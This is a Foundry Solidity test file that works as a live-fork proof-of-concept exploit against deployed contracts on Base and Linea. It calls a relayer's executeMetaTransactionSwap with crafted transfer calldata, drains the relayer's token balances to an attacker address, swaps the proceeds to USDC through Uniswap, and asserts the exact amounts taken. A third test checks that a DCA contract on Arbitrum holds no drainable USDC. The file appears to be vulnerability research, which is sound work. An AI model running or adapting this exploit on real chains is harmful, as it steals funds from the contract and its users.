// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.28;

import {Test} from "forge-std/Test.sol";
import {console2} from "forge-std/console2.sol";

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

struct MetaTransactionV0 {
    address user;
    address targetContract;
    bytes data;
    uint256 amount;
    address token;
    bool isNative;
    address spender;
    uint256 nativeValue;
}

interface IOldRelayerV0 {
    function executeMetaTransactionSwap(MetaTransactionV0 calldata _metaTx) external payable;
    function owner() external view returns (address);
    function paused() external view returns (bool);
}

interface ISwapRouter02 {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

struct PositionArgs { address fromToken; address toToken; uint256 amount; uint256 interval; uint256 frequency; }
interface IDCA {
    function CreatePositionDepositOnly(PositionArgs calldata position) external;
    function removePosition(uint256 positionId) external;
    function paused() external view returns (bool);
}

/// @notice EX-212 live fork proofs at fresh pins (Base 74764681, Linea 32983272, Arbitrum 536385433).
/// Run from broadcast/: forge test --match-path test/Ex212Fork.t.sol -vv
contract Ex212ForkTest is Test {
    address constant OLDR = 0x10c112A6032dC97ec8854457FA3961D29dB2045A;
    address constant USDBC = 0xd9aAEc86B65D86f6A7B5B1b0c42FFA531710b6CA;
    address constant DAI = 0x50c5725949A6F0c72E6C4a641F24049A917DB0Cb;
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant BSHIB = 0xfEA9DcDc9E23a9068bF557AD5b186675C61d33eA;
    address constant USDC_BASE = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address constant SWAP_ROUTER02 = 0x2626664c2603336E57B271c5C0b26F421741e481;
    address constant USDC_LINEA = 0x176211869cA2b568f2A7D4EE941E073a821EE1ff;
    address constant DCA = 0x998D4f9A36d196c762C6A646733E63d9eD1b980D;
    address constant USDC_ARB = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    address constant ATTACKER = address(0xB212);

    function _drainOne(address token) internal returns (uint256 delta) {
        uint256 bal = IERC20X(token).balanceOf(OLDR);
        if (bal == 0) return 0;
        MetaTransactionV0 memory mt = MetaTransactionV0({
            user: ATTACKER, targetContract: token,
            data: abi.encodeWithSignature("transfer(address,uint256)", ATTACKER, bal),
            amount: 0, token: token, isNative: false, spender: ATTACKER, nativeValue: 0
        });
        uint256 before = IERC20X(token).balanceOf(ATTACKER);
        uint256 g0 = gasleft();
        vm.prank(ATTACKER);
        IOldRelayerV0(OLDR).executeMetaTransactionSwap(mt);
        uint256 gasUsed = gasleft() < g0 ? g0 - gasleft() : 0;
        delta = IERC20X(token).balanceOf(ATTACKER) - before;
        console2.log("drain token", token);
        console2.log("  balanceBefore", bal);
        console2.log("  delta", delta);
        console2.log("  callGas", gasUsed);
        assertEq(delta, bal);
    }

    function _swapToUsdc(address token, uint24 fee, uint256 amt) internal returns (uint256 out, uint256 g) {
        if (amt == 0) return (0, 0);
        vm.startPrank(ATTACKER);
        IERC20X(token).approve(SWAP_ROUTER02, type(uint256).max);
        uint256 before = IERC20X(USDC_BASE).balanceOf(ATTACKER);
        uint256 g0 = gasleft();
        out = ISwapRouter02(SWAP_ROUTER02).exactInputSingle(ISwapRouter02.ExactInputSingleParams({
            tokenIn: token, tokenOut: USDC_BASE, fee: fee, recipient: ATTACKER,
            amountIn: amt, amountOutMinimum: 0, sqrtPriceLimitX96: 0
        }));
        g = g0 - gasleft();
        vm.stopPrank();
        assertEq(IERC20X(USDC_BASE).balanceOf(ATTACKER) - before, out, "swap balance delta");
        console2.log("swap token", token);
        console2.log("  amountIn", amt);
        console2.log("  usdcOut", out);
        console2.log("  callGas", g);
    }

    function test_EX212_Base_drain_and_exit() public {
        vm.createSelectFork("https://base-rpc.publicnode.com", 74764681);
        assertEq(block.chainid, 8453);
        console2.log("fork Block Base", block.number);
        uint256 d1 = _drainOne(USDBC);
        uint256 d2 = _drainOne(DAI);
        uint256 d3 = _drainOne(WETH);
        uint256 d4 = _drainOne(BSHIB);
        (uint256 o1,) = _swapToUsdc(USDBC, 100, d1);
        (uint256 o2,) = _swapToUsdc(DAI, 100, d2);
        (uint256 o3,) = _swapToUsdc(WETH, 500, d3);
        (uint256 o4,) = _swapToUsdc(BSHIB, 500, d4);
        uint256 total = o1 + o2 + o3 + o4;
        console2.log("TOTAL USDC OUT (6d)", total);
        assertEq(total, 4976721, "exact fork exit USDC");
    }

    function test_EX212_Linea_drain() public {
        vm.createSelectFork("https://rpc.linea.build", 32983272);
        assertEq(block.chainid, 59144);
        console2.log("fork Block Linea", block.number);
        console2.log("owner", IOldRelayerV0(OLDR).owner());
        console2.log("paused", IOldRelayerV0(OLDR).paused());
        assertEq(_drainOne(USDC_LINEA), 54507, "Linea USDC drain");
    }

    function test_EX212_ArbDca_now_zero_negative_control() public {
        vm.createSelectFork("https://arb1.arbitrum.io/rpc", 536385433);
        assertEq(block.chainid, 42161);
        assertEq(IERC20X(USDC_ARB).balanceOf(DCA), 0, "DCA USDC zero at fresh pin");
        uint256 ethBal = DCA.balance;
        console2.log("DCA native ETH wei", ethBal);
        assertEq(ethBal, 1022048974649932, "native ETH unchanged (not drainable by ERC20 branch)");
        vm.startPrank(address(0xA11CE));
        IERC20X(USDC_ARB).approve(DCA, type(uint256).max);
        IDCA(DCA).CreatePositionDepositOnly(PositionArgs({fromToken: USDC_ARB, toToken: USDC_ARB, amount: 1, interval: 1 days, frequency: 1}));
        (bool ok,) = DCA.call(abi.encodeWithSignature("removePosition(uint256)", 1));
        vm.stopPrank();
        assertFalse(ok, "removePosition fails with zero vault token balance");
        assertEq(IERC20X(USDC_ARB).balanceOf(address(0xA11CE)), 0, "no token gain");
    }
}
